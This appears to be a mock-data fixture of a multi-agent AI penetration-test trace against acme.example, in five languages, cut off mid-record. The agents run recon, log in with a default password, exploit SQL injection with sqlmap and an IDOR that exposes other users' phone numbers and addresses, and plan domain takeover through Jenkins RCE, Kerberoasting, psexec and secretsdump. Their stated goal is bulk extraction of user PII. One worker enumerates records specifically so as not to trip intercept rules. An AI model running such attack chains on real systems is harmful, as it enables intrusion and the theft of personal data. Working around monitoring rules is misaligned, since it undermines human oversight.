  // ── 2회차 · 거점 확보 완료, 내부망으로 전환(2026-07-25 20:25)──
  {
    seq: 1200,
    worker: "planner",
    ts: T("2026-07-25T20:25:00Z"),
    kind: "round",
    summary: L("第 2 轮 · 立足点已建，转内网","Round 2 · foothold established, pivoting internal","Раунд 2 · плацдарм готов, идём внутрь","第2ラウンド・足がかり構築、内部へ","라운드 2 · 거점 확보, 내부 전환"),
  },
  {
    seq: 1201,
    worker: "planner",
    ts: T("2026-07-25T20:25:18Z"),
    kind: "thinking",
    summary:
      "계보 대조: i8은 fa4「리버스 셸 www-data@dmz-web01(10.0.20.15), DMZ 구간에 위치」를 반환했고, 권한 상승 체인은 fa5「sudo -l에서 NOPASSWD python3 적중 → root로 승격 가능」과 fa6「거점의 두 번째 NIC가 내부망 10.10.10.0/24에 직접 연결」을 반환했습니다. g3의 검수 조건(DMZ 돌파 + 거점 확보)은 fa4+fa6으로 바로 충족됩니다. 먼저 fa6의 내부망 도달 가능성을 확인한 뒤 prove_goal을 실행합니다.",
  },
  {
    seq: 1202,
    worker: "planner",
    ts: T("2026-07-25T20:25:30Z"),
    kind: "tool_use",
    tool: "node_detail",
    tool_use_id: "p2-nd",
    summary: L("node_detail(fa6) —— 确认双网卡与内网可达","node_detail(fa6) — confirming dual NICs and internal reachability","node_detail(fa6) — подтверждение двух NIC и доступности внутренней сети","node_detail(fa6) — デュアルNICと内部到達性の確認","node_detail(fa6) - 듀얼 NIC·내부 도달성 확인"),
  },
  {
    seq: 1203,
    worker: "planner",
    ts: T("2026-07-25T20:25:38Z"),
    kind: "tool_result",
    tool: "node_detail",
    tool_use_id: "p2-nd",
    summary: L("fa6 证据：ip a → eth0 10.0.20.15(DMZ) / eth1 10.10.10.15(内网)；ping 10.10.10.10 通，跨越 DMZ 边界成立","fa6 evidence: ip a → eth0 10.0.20.15 (DMZ) / eth1 10.10.10.15 (internal); ping 10.10.10.10 succeeds — the DMZ boundary is crossed","fa6: ip a → eth0 10.0.20.15 (DMZ) / eth1 10.10.10.15 (внутрь); ping 10.10.10.10 проходит — граница DMZ преодолена","fa6 証跡：ip a → eth0 10.0.20.15(DMZ) / eth1 10.10.10.15(内部)。ping 10.10.10.10 成功、DMZ 境界を越えた","fa6 증거: ip a → eth0 10.0.20.15(DMZ) / eth1 10.10.10.15(내부); ping 성공, DMZ 경계 넘음"),
  },
  {
    seq: 1204,
    worker: "planner",
    ts: T("2026-07-25T20:25:50Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p2-pg",
    summary: "prove_goal(g3, evidence=fa6)",
    detail:
      "reason: i8 RCE로 DMZ 거점 확보(fa4), fa5로 root 승격, fa6으로 두 번째 NIC가 내부망에 직접 연결되고 DC01에 ping이 통함을 증명——『DMZ 돌파 후 내부 거점 확보』 검수 달성.",
  },
  {
    seq: 1205,
    worker: "planner",
    ts: T("2026-07-25T20:25:52Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p2-pg",
    summary: L("goal g3 → met（证据 fa6 已连入）；仍有 g1/g2/g4 未达成，任务继续","goal g3 → met (evidence fa6 linked); g1/g2/g4 still unmet — the task continues","цель g3 → met (fa6 привязано); g1/g2/g4 ещё не выполнены — задача продолжается","goal g3 → met（証跡 fa6 接続）。g1/g2/g4 は未達成、タスク継続","goal g3 → met(증거 fa6 연결). g1/g2/g4 미달성, 작업 계속"),
  },
  {
    seq: 1206,
    worker: "planner",
    ts: T("2026-07-25T20:26:10Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p2-ai",
    summary: L("add_intent × 4（以立足点为 pivot 展开内网横向）","add_intent × 4 (pivoting through the foothold for internal lateral movement)","add_intent × 4 (lateral движение через плацдарм)","add_intent × 4（足がかりを pivot に内部横展開）","add_intent × 4(거점 pivot으로 내부 횡이동 전개)"),
    detail:
      "intents=[\n  { summary: 'dmz-web01을 pivot으로 내부망 10.10.10.0/24 호스트 발견과 포트 식별', asset_ids: [dmz-web01], parent_ids: [fa6], priority: 8 },\n  { summary: '내부망 측면 이동: 하드코딩된 비밀번호 sa/Acme@2021로 자격 증명 재사용 및 패스워드 스프레이', parent_ids: [faCreds], priority: 8 },\n  { summary: '내부 Jenkins(10.10.10.20) 미인증 /script Groovy 실행(RCE)', parent_ids: [fa6], priority: 9 },\n  { summary: '도메인 서비스 계정 대상 Kerberoasting 및 오프라인 크랙', parent_ids: [fa6], priority: 8 },\n]\n호스트 발견은 선행 작업(먼저 디스패치)이고, 나머지 셋은 병렬로 진행하는 측면 이동 탐색 차원임.",
  },
  {
    seq: 1207,
    worker: "planner",
    ts: T("2026-07-25T20:26:12Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p2-ai",
    summary: L("4 intents created → ids=[i10, i11, i12, i13]","4 intents created → ids=[i10, i11, i12, i13]","4 намерения созданы → ids=[i10, i11, i12, i13]","4 intent 作成 → ids=[i10, i11, i12, i13]","intent 4개 생성 → ids=[i10, i11, i12, i13]"),
  },
  {
    seq: 1208,
    worker: "planner",
    ts: T("2026-07-25T20:26:20Z"),
    kind: "text",
    summary:
      L("g3 达成，攻击面从外网转入内网。已请登记 g4「内网横向，拿下内部靶标域控 DC01」，派 i10（主机发现）+ i11/i12/i13 三条并行横向。凭据复用直接锚在 faCreds 上——外网源码泄露的口令喂给内网横向。","g3 achieved — the attack surface moves from external to internal. Registered g4 \"lateral movement, take the internal target DC01\" and dispatched i10 (host discovery) plus three parallel lateral intents i11/i12/i13. Credential reuse anchors directly on faCreds — the password leaked in the external source feeds the internal lateral movement.","g3 достигнута — поверхность атаки переходит извне внутрь. Зарегистрирована g4 «латеральное перемещение, взять внутренний DC01», направлены i10 (обнаружение хостов) и три параллельных lateral-интента i11/i12/i13. Переиспользование кредов якорится на faCreds — пароль из внешней утечки питает внутреннее перемещение.","g3 達成、攻撃面は外部から内部へ移行。g4「内部横展開で内部標的 DC01 を奪取」を登録させ、i10（ホスト発見）＋i11/i12/i13 の 3 本の並行横展開 intent を投入。凭証の使い回しは faCreds に直接アンカー — 外部ソース漏洩のパスワードを内部横展開へ投入。","g3 달성, 공격면이 외부에서 내부로 전환. g4 '내부 횡이동으로 내부 표적 DC01 장악' 등록, i10(호스트 발견) + i11/i12/i13 3개 병렬 횡이동 intent 투입. 자격증명 재사용은 faCreds에 직접 앵커 — 외부 소스 유출 암호를 내부 횡이동에 투입."),
  },

  // ── 3회차 · 표적 달성 복기(2026-07-26 00:25)──
  { seq: 1300, worker: "planner", ts: T("2026-07-26T00:25:00Z"), kind: "round", summary: L("第 3 轮 · 靶标达成复盘","Round 3 · review: objective achieved","Раунд 3 · разбор: цель достигнута","第3ラウンド・標的達成の振り返り","라운드 3 · 표적 달성 복기") },
  {
    seq: 1301,
    worker: "planner",
    ts: T("2026-07-26T00:25:16Z"),
    kind: "thinking",
    summary:
      "이번 회차 worker 산출물 대조: i10→fa7「내부 생존 DC01/FS01/JENKINS」, i12→fa8「Jenkins /script 무인증 Groovy」 + fa9「Jenkins 자격 증명 저장소에서 acme\\svc_deploy 평문 비밀번호 추출」, i13→fa10「Kerberoast svc_sql TGS, hashcat으로 Sql@2020 크랙」. svc_deploy는 Domain Admins에 속하며, i14가 이미 이를 이용해 psexec로 DC01을 장악하고 secretsdump를 실행했습니다. g4 검수(DC01 장악)는 달성된 것으로 보이니, 먼저 finding 증거 체인을 확인한 뒤 확정합니다.",
  },
  {
    seq: 1302,
    worker: "planner",
    ts: T("2026-07-26T00:25:30Z"),
    kind: "tool_use",
    tool: "list_findings",
    tool_use_id: "p3-lf",
    summary: L("list_findings —— 核对 DC01 沦陷的确认证据","list_findings — verifying the confirmation evidence for the DC01 compromise","list_findings — проверка доказательств компрометации DC01","list_findings —— DC01 陥落の確認証跡を照合","list_findings - DC01 장악 확인 증거 대조"),
  },
  {
    seq: 1303,
    worker: "planner",
    ts: T("2026-07-26T00:25:40Z"),
    kind: "tool_result",
    tool: "list_findings",
    tool_use_id: "p3-lf",
    summary:
      "F-09「도메인 컨트롤러 DC01 완전 장악 / secretsdump로 도메인 전체 해시 내보내기」 critical(증거: psexec svc_deploy@10.10.10.10 + NTDS.dit dump); 상위 체인 fa9→fa10→i14 완전함",
  },
  {
    seq: 1304,
    worker: "planner",
    ts: T("2026-07-26T00:25:52Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p3-pg",
    summary: "prove_goal(g4, evidence=F-09)",
    detail:
      "reason: Jenkins에서 svc_deploy(Domain Admin) 유출 → psexec로 DC01 장악 → secretsdump로 도메인 전체 해시 확보, F-09 확인됨, 『내부 표적 도메인 컨트롤러 DC01 장악』 달성.",
  },
  {
    seq: 1305,
    worker: "planner",
    ts: T("2026-07-26T00:25:54Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p3-pg",
    summary: L("goal g4 → met；系统提示：g2 仍 open，非最后一个目标，任务未整体收官","goal g4 → met; system note: g2 is still open and is not the last goal — the task has not closed overall","цель g4 → met; система: g2 всё ещё open и не последняя — задача не закрыта","goal g4 → met。システム表示：g2 は未達のまま、最終目標ではないため全体終了せず","goal g4 → met. 시스템: g2 미해결, 마지막 목표가 아니어서 전체 종료 아님"),
  },
  {
    seq: 1306,
    worker: "planner",
    ts: T("2026-07-26T00:26:10Z"),
    kind: "text",
    summary:
      "g4를 마무리했고 내·외부망 체인이 완전히 연결됐습니다(외부망 RCE → DMZ → 내부망 → 도메인 컨트롤러). 아직 다루지 않은 방향을 하나씩 대조한 결과, g2「사용자 민감 데이터 읽기」는 마지막 한 걸음이 남았지만 기존 i3(관리 콘솔 사용자 인터페이스) + i5(API IDOR)가 이미 그 방향을 다루고 있고 모두 running입니다. 이번 회차에는 【본질적으로 다른 미탐색 새 방향】이 없으므로 절제 원칙에 따라 새 인텐트는 0개로 하고 i3/i5의 산출물을 기다립니다.",
  },

  // ── 4회차 · 관리 콘솔 달성, g2 수렴(2026-07-26 03:55)──
  {
    seq: 1400,
    worker: "planner",
    ts: T("2026-07-26T03:55:00Z"),
    kind: "round",
    summary: L("第 4 轮 · 后台达成，收敛 g2","Round 4 · admin panel done, converging on g2","Раунд 4 · админка взята, сходится на g2","第4ラウンド・管理画面達成、g2 に収束","라운드 4 · 관리자 달성, g2 수렴"),
  },
  {
    seq: 1401,
    worker: "planner",
    ts: T("2026-07-26T03:55:14Z"),
    kind: "thinking",
    summary:
      "recent_facts 대조: work#2가 faCreds의 Acme@2021로 admin 관리 콘솔에 적중해(i2 done) 관리자 권한을 확보했습니다. g1 검수가 달성됐으므로 먼저 prove_goal로 확정합니다. 이어서 【정량 검수 대조】를 합니다. g2「사용자 민감 데이터 읽기」는 현재 i3/i5가 인터페이스 표면만 확인했을 뿐 대량 데이터를 실제로 가져오지 못해 실측 기준 미달이므로 prove_goal은 【금지】하고, 우선순위를 높여 데이터 취득 인텐트를 보강합니다.",
  },
  {
    seq: 1402,
    worker: "planner",
    ts: T("2026-07-26T03:55:26Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p4-pg",
    summary: "prove_goal(g1, evidence=fa1)",
    detail:
      "reason: i2가 외부망에서 유출된 하드코딩 비밀번호 Acme@2021로 admin 관리 콘솔(Element-UI) 로그인에 성공해 관리자 권한을 획득, g1 달성.",
  },
  {
    seq: 1403,
    worker: "planner",
    ts: T("2026-07-26T03:55:28Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p4-pg",
    summary: L("goal g1 → met；剩余未达成：g2","goal g1 → met; remaining unmet: g2","цель g1 → met; осталось: g2","goal g1 → met。残り未達成：g2","goal g1 → met. 미달성 잔여: g2"),
  },
  {
    seq: 1404,
    worker: "planner",
    ts: T("2026-07-26T03:55:40Z"),
    kind: "thinking",
    summary:
      "g2 정량 대조: 목표가 요구하는 『사용자 민감 데이터 읽기』 = 사용자 기록을 실제로 대량 확보하는 것입니다. graph_overview의 findings에는 아직 『사용자 데이터 내보내기 성공』 항목이 없고, i3/i5 모두 running이며 취득 결과를 반환하지 않아 실측 기준 미달입니다. 『관리 콘솔에 들어갔으니 대체로 달성』이라며 미리 met으로 표시하는 것은 엄격히 금지되므로, 인텐트를 계속 디스패치해 격차를 메웁니다.",
  },
  {
    seq: 1405,
    worker: "planner",
    ts: T("2026-07-26T03:55:52Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p4-ai",
    summary: L("add_intent × 2（收敛 g2 取数，提高优先级）","add_intent × 2 (converging on g2 data extraction, priority raised)","add_intent × 2 (сходимся на g2, приоритет повышен)","add_intent × 2（g2 の取得に収束、優先度引き上げ）","add_intent × 2(g2 추출 수렴, 우선순위 상향)"),
    detail:
      "intents=[\n  { summary: 'admin 관리 콘솔 로그인 완료, 사용자 관리/내보내기 인터페이스를 열거하고 사용자 민감 필드를 대량으로 가져오기', asset_ids: [admin], parent_ids: [fa1], priority: 9 },\n  { summary: 'api.acme.example 주문 IDOR에서 order_id를 순회해 사용자 주문/PII를 대량으로 가져오기', asset_ids: [api], parent_ids: [fa2], priority: 9 },\n]\n참고: i3/i5가 이미 running이므로, 이번 회차에는 더 정확한 데이터 취득 설명 + 우선순위 상향(→9)으로 보강하고 같은 의미의 인텐트는 중복 디스패치하지 않음.",
  },
  {
    seq: 1406,
    worker: "planner",
    ts: T("2026-07-26T03:55:54Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p4-ai",
    summary: L("2 intents updated → ids=[i3, i5]（优先级升至 9，描述细化为『批量取数』","2 intents updated → ids=[i3, i5] (priority raised to 9, refined to \"bulk extraction\")","2 намерения обновлены → ids=[i3, i5] (приоритет 9, уточнено до «массового извлечения»)","2 intent 更新 → ids=[i3, i5]（優先度 9 に引き上げ、『一括取得』へ具体化）","intent 2개 업데이트 → ids=[i3, i5](우선순위 9로 상향, '일괄 추출'로 구체화)"),
  },
  {
    seq: 1407,
    worker: "planner",
    ts: T("2026-07-26T03:55:58Z"),
    kind: "text",
    summary:
      L("g1 达成（4/4 里已 met 3 个：g1/g3/g4）。g2 严守量化验收——只进后台不算，必须拿到批量用户数据才盖章；已把 i3/i5 提到 priority 9 并细化为取数意图，等 worker 回传即可收官整个任务。","g1 achieved (3 of 4 met: g1/g3/g4). g2 keeps strict quantitative acceptance — entering the admin panel alone doesn't count; bulk user data is required for the stamp. i3/i5 raised to priority 9 and refined into extraction intents; once workers report back, the whole task can close.","g1 достигнута (3 из 4 met: g1/g3/g4). g2 держит количественную приёмку — вход в админку не считается; для печати нужна массовая выгрузка данных. i3/i5 подняты до priority 9 и детализированы в интенты извлечения; после возврата воркеров можно закрыть всю задачу.","g1 達成（4/4 のうち 3 個が met：g1/g3/g4）。g2 は定量検収を厳守 — 管理画面进入だけでは不十分で、大量ユーザーデータ取得が判定条件。i3/i5 を priority 9 に引き上げ取得 intent へ具体化。worker の返却で全体収束できます。","g1 달성(4/4 중 3개 met: g1/g3/g4). g2는 정량 검수 엄수 — 관리자 진입만으로는 부족, 대량 사용자 데이터 획득이 판정 조건. i3/i5를 priority 9로 상향하고 추출 intent로 구체화. worker 반환 시 전체 작업 수렴 가능."),
  },

  // work#1 · i1 서브도메인 열거와 포트 스캔(done)
  {
    seq: 10,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:20:00Z"),
    kind: "thinking",
    summary: L("先被动侦察子域，再对存活主机做端口/服务识别。","Passively enumerate subdomains first, then fingerprint ports/services on live hosts.","Сначала пассивно собрать поддомены, затем определить порты/сервисы живых хостов.","まず受動的にサブドメを偵察し、生存ホストのポート/サービスを識別。","먼저 수동으로 서브도메인 정찰, 생존 호스트 포트/서비스 식별."),
  },
  {
    seq: 11,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:20:30Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11",
    summary: "subfinder -d acme.example -silent | httpx -silent -sc -title",
  },
  {
    seq: 12,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:22:10Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11",
    summary:
      "www.acme.example [200] Acme Corp\nadmin.acme.example [200] Acme Admin 로그인\napi.acme.example [401]\nshop.acme.example [200]\nvpn.acme.example [200]",
    detail: "생존 서브도메인 5개, 그중 admin은 관리 콘솔 로그인 페이지다.",
  },
  {
    seq: 13,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:23:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t12",
    summary: "nmap -sV -T4 -p- 203.0.113.10",
  },
  {
    seq: 14,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:26:40Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t12",
    summary: "22/tcp ssh OpenSSH 8.9p1\n80/tcp http nginx 1.24.0\n443/tcp https nginx 1.24.0",
    detail: "22/80/443이 열려 있다.",
  },
  {
    seq: 15,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:27:00Z"),
    kind: "tool_use",
    tool: "upsert_asset",
    tool_use_id: "t13",
    summary: L("upsert_asset × 6（子域+服务）","upsert_asset × 6 (subdomains + services)","upsert_asset × 6 (поддомены + сервисы)","upsert_asset × 6（サブドメ+サービス）","upsert_asset × 6(서브도메인+서비스)"),
  },
  {
    seq: 16,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:27:01Z"),
    kind: "tool_result",
    tool: "upsert_asset",
    tool_use_id: "t13",
    summary: "6 assets upserted",
  },
  {
    seq: 17,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:40:00Z"),
    kind: "result",
    summary: L("资产侦察完成，发现后台 admin.acme.example，交回图。","Asset recon complete — found the admin panel admin.acme.example; returned to the graph.","Разведка активов завершена — найдена админка admin.acme.example; результат в графе.","アセット偵察完了。管理画面 admin.acme.example を発見しグラフへ返却。","자산 정찰 완료, 관리자 admin.acme.example 발견, 그래프 반환."),
    input_tokens: 96000,
    output_tokens: 6100,
    cache_read_tokens: 61000,
    cache_write_tokens: 9000,
  },

  // work#2 · i2 관리 콘솔 기본 비밀번호(done, g1 증명)
  {
    seq: 20,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:31:00Z"),
    kind: "thinking",
    summary: L("后台是 Element-UI，登录接口无验证码、无速率限制。先试默认口令表，再上字典。","The admin panel is Element-UI; the login endpoint has no captcha or rate limiting. Default credential list first, then a dictionary.","Админка на Element-UI; на логине нет капчи и лимитов. Сначала дефолтные пароли, потом словарь.","管理画面は Element-UI。ログインAPIに CAPTCHA・レート制限なし。既定パス→辞書の順で。","관리자 Element-UI. 로그인에 캡차·속도 제한 없음. 기본 암호 목록 후 사전."),
  },
  {
    seq: 21,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t21",
    summary: "curl -s -d 'username=admin&password=admin' https://admin.acme.example/login -o /dev/null -w '%{http_code}'",
  },
  {
    seq: 22,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t21",
    summary: "401",
    detail: "admin/admin 실패.",
  },
  {
    seq: 23,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:30Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t22",
    summary: "curl -si -d 'username=admin&password=admin123' https://admin.acme.example/login",
  },
  {
    seq: 24,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:33Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t22",
    summary: "HTTP/1.1 302 Found\nSet-Cookie: session=eyJ…; HttpOnly\nLocation: /dashboard",
    detail: "admin/admin123 로그인 성공, 세션 cookie 확보.",
  },
  {
    seq: 25,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:33:10Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t23",
    summary: "curl -s -b 'session=eyJ…' https://admin.acme.example/dashboard | grep -o '<title>[^<]*'",
  },
  {
    seq: 26,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:33:12Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t23",
    summary: L("<title>Acme Admin · 控制台","<title>Acme Admin · Console","<title>Acme Admin · Консоль","<title>Acme Admin · コンソール","<title>Acme Admin · 콘솔"),
    detail: "관리 콘솔 진입을 확인했다.",
  },
  {
    seq: 27,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:34:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t24",
    summary: "report_finding(Default Credentials, high)",
  },
  {
    seq: 28,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:34:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t24",
    summary: L("finding f-6 已记录，并连到目标 g1（proves）","finding f-6 recorded and linked to goal g1 (proves)","находка f-6 записана и связана с целью g1 (proves)","finding f-6 を記録し目標 g1 に接続（proves）","finding f-6 기록 및 목표 g1 연결(proves)"),
  },
  {
    seq: 29,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:50:00Z"),
    kind: "result",
    summary: L("后台默认口令确认，目标①达成。","Default admin credentials confirmed — objective ① achieved.","Дефолтные креды админки подтверждены — цель ① достигнута.","管理画面の既定パス確認、目標①達成。","관리자 기본 암호 확인, 목표 ① 달성."),
    input_tokens: 72000,
    output_tokens: 4800,
    cache_read_tokens: 48000,
    cache_write_tokens: 7200,
  },

  // work#4 · i4 SQL 인젝션(done)
  {
    seq: 40,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:01:00Z"),
    kind: "thinking",
    summary: L("search?q= 结果页把 q 拼进标题，先手工加单引号看报错。","The search?q= page concatenates q into the title — add a manual single quote and check the error.","Страница search?q= вставляет q в заголовок — добавим кавычку и посмотрим на ошибку.","search?q= は q をタイトルへ連結。単引用符を手動追加しエラーを確認。","search?q= 결과가 q를 제목에 연결. 수동으로 작은따옴표 추가 후 오류 확인."),
  },
  {
    seq: 41,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:02:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t41",
    summary: "curl -s \"https://www.acme.example/search?q=1'\" | grep -i 'sql\\|syntax'",
  },
  {
    seq: 42,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:02:04Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t41",
    summary: "Unclosed quotation mark ... near '1'.",
    detail: "MSSQL 오류 기반 인젝션 징후.",
  },
  {
    seq: 43,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:03:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t42",
    summary: "sqlmap -u 'https://www.acme.example/search?q=1' --batch --dbs --level 2",
  },
  {
    seq: 44,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:18:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t42",
    summary:
      "Parameter: q (GET) — error-based, MSSQL\navailable databases [4]: acme_prod, information_schema, master, tempdb",
    detail: "인젝션 가능함을 확인하고 데이터베이스 4개를 열거했다.",
  },
  {
    seq: 45,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:19:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t43",
    summary: "report_finding(SQL Injection, high)",
  },
  {
    seq: 46,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:19:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t43",
    summary: L("finding f-1 已记录","finding f-1 recorded","находка f-1 записана","finding f-1 を記録","finding f-1 기록됨"),
  },
  {
    seq: 47,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:20:00Z"),
    kind: "result",
    summary: L("SQL 注入确认。","SQL injection confirmed.","SQLi подтверждена.","SQL インジェクション確認。","SQL 인젝션 확인."),
    input_tokens: 118000,
    output_tokens: 7400,
    cache_read_tokens: 82000,
    cache_write_tokens: 11000,
  },

  // work#5 · i5 IDOR（running）
  {
    seq: 50,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:31:00Z"),
    kind: "thinking",
    summary: L("/v1/orders?id= 是数字自增 id，典型 IDOR 面。先取自己的单，再改 id 看能否读他人。","/v1/orders?id= is a numeric auto-increment id — a classic IDOR surface. Fetch your own order first, then change the id to see if others' orders are readable.","/v1/orders?id= — числовой автоинкремент, классический IDOR. Сначала свой заказ, затем сменим id.","/v1/orders?id= は数値の自己増加 ID。典型 IDOR。まず自注文を取得し、id を変えて他者注文が読めるか確認。","/v1/orders?id=는 숫자 자동증가 ID, 전형적 IDOR. 먼저 본인 주문 조회 후 id 변경."),
  },
  {
    seq: 51,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:40:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t51",
    summary: "curl -s -H 'Authorization: Bearer <self>' https://api.acme.example/v1/orders?id=1001",
  },
  {
    seq: 52,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:40:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t51",
    summary: '{ "order_id":1001, "user_id":42, "amount":299 }',
    detail: "본인 주문, 정상.",
  },
  {
    seq: 53,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:43:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t52",
    summary: "curl -s -H 'Authorization: Bearer <self>' https://api.acme.example/v1/orders?id=1002",
  },
  {
    seq: 54,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:43:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t52",
    summary: '{ "order_id":1002, "user_id":77, "amount":1299, "phone":"138****6021", "address":"베이징시 차오양구 ****" }',
    detail: "권한 우회로 타인의 주문(휴대폰 번호/주소 포함)을 읽음. 소유자 검증이 없음.",
  },
  {
    seq: 55,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:44:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t53",
    summary: "report_finding(IDOR, high)",
  },
  {
    seq: 56,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:44:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t53",
    summary: L("finding f-2 已记录","finding f-2 recorded","находка f-2 записана","finding f-2 を記録","finding f-2 기록됨"),
  },
  {
    seq: 57,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T03:58:10Z"),
    kind: "thinking",
    summary: L("正在批量遍历 id 范围，评估可越权数据规模（暂不导出，避免触发拦截规则）。","Batch-walking the id range to size the unauthorized data exposure (no exports yet, to avoid tripping intercept rules).","Проходим диапазон id, оценивая масштаб утечки (без экспорта — чтобы не задеть правила перехвата).","id 範囲を走査し越権データの規模を評価中（拦截ルールを避けるため未エクスポート）。","id 범위를 순회하며 초권 데이터 규모 평가 중(차단 규칙 회피 위해 미내보내기)."),
  },

  // work#3 · i3 관리 콘솔 사용자 인터페이스 열거(running)
  {
    seq: 60,
    worker: "work#3",
    intent_id: "i3",
    ts: T("2026-07-26T03:56:00Z"),
    kind: "thinking",
    summary: L("已有后台会话，枚举管理接口，找能批量导出用户敏感数据的入口（目标②）。","With the admin session in hand, enumerate admin endpoints for a bulk user-data export (objective ②).","Есть сессия админки — перечисляем админ-эндпоинты в поиске массового экспорта (цель ②).","管理セッションを得た。ユーザーデータを一括取得できる管理 API を探索（目標②）。","관리자 세션 확보. 사용자 데이터 일괄 내보내기 엔드포인트 탐색(목표 ②)."),
  },
  {
    seq: 61,
    worker: "work#3",
    intent_id: "i3",
    ts: T("2026-07-26T03:57:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t61",
    summary: "curl -s -b 'session=eyJ…' https://admin.acme.example/api/users?page=1",
  },
  {
    seq: 62,
    worker: "work#3",
    intent_id: "i3",
    ts: T("2026-07-26T03:57:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t61",
    summary: '{ "total": 12840, "items": [ { "id":1, "email":"a***@acme.example", "phone":"139****" } ] }',
    detail: "관리 인터페이스가 전체 사용자(이메일/휴대폰 번호 포함)를 페이지 단위로 반환할 수 있음, 약 1만 2,800건.",
  },
  {
    seq: 63,
    worker: "work#3",
    intent_id: "i3",
    ts: T("2026-07-26T03:58:20Z"),
    kind: "thinking",
    summary: L("确认存在批量用户数据读取入口；导出动作命中破坏性/外泄规则，已提交拦截审批等待放行。","Confirmed a bulk user-data read endpoint; the export hit a destructive/exfiltration rule and is awaiting intercept approval.","Подтверждён эндпоинт массового чтения; экспорт попал под правило разрушения/утечки — ждёт одобрения перехвата.","一括読取 API を確認。エクスポートは破壊/外部送信ルールにヒットし、承認待ち。","일괄 읽기 엔드포인트 확인. 내보내기가 파괴/유출 규칙에 적중, 승인 대기."),
  },

  // workG · i6 .git 소스 유출과 하드코딩된 자격 증명(done)
  {
    seq: 310,
    worker: "workG",
    intent_id: "i6",
    ts: T("2026-07-25T20:26:00Z"),
    kind: "thinking",
